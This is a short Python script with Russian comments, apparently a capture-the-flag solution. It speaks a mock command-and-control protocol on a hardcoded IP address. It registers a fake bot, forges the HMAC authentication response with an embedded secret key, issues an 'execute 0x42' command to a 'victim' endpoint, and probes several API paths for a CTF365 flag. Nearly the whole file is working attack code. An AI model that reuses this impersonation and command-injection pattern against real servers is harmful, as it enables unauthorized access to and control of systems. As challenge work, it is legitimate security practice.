#!/usr/bin/env python3
"""Полный протокол C2: register -> auth(HMAC) -> execute 0x42 -> чтение результата."""
import hashlib, hmac, json, re, subprocess, time
C = 'http://89.108.116.126:8104'
UA = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/120.0.0.0'
KEY = bytes.fromhex('584453851f29430a4b3310a1287c59549e37d4ceb305a50b685515d2ef62bc10')
FLAG = re.compile(r'CTF365\{[^}]{1,200}\}')

def req(method, path, obj=None, form=None, follow=True):
    cmd = ['curl', '-sS', '-m', '20', '-A', UA, '-X', method, C + path, '-H', 'Accept: application/json,*/*']
    if follow: cmd.append('-L')
    if obj is not None:
        cmd += ['-H', 'Content-Type: application/json', '-d', json.dumps(obj)]
    if form is not None:
        cmd += ['-H', 'Content-Type: application/x-www-form-urlencoded', '--data', form]
    return subprocess.run(cmd, capture_output=True, text=True).stdout

reg = json.loads(req('POST', '/api/register', {'bot_id': 'tb01'}))
ch = reg['challenge']
resp = hmac.new(KEY, bytes.fromhex(ch), hashlib.sha256).hexdigest()
auth = json.loads(req('POST', '/api/auth', {'bot_id': 'tb01', 'challenge': ch, 'response': resp}))
panel = auth['operator_panel']
print('panel:', panel)

out = req('POST', panel + '/victim/tb01/execute', form='cmd_id=0x42')
print('\n════ execute 0x42 ════')
print(out[:1200])
for m in FLAG.finditer(out):
    print('!!! ФЛАГ:', m.group(0))
time.sleep(0.5)

# читаем результат разными способами
for path, obj in [(panel + '/victim/tb01', None), ('/api/result', {'bot_id': 'tb01'}),
                  ('/api/result', {'bot_id': 'tb01', 'cmd': '0x42', 'data': {'status': 'success', 'message': 'ACK'}}),
                  ('/api/command', {'bot_id': 'tb01'}), ('/api/data', {'bot_id': 'tb01'})]:
    o = req('POST' if obj else 'GET', path, obj=obj)
    hits = FLAG.findall(o)
    print(f'\n════ {path} {"POST" if obj else "GET"} ════ длина {len(o)} флаги={hits}')
    if hits:
        for h in hits: print('!!! ФЛАГ:', h)
    else:
        print(o[:400])
    time.sleep(0.4)
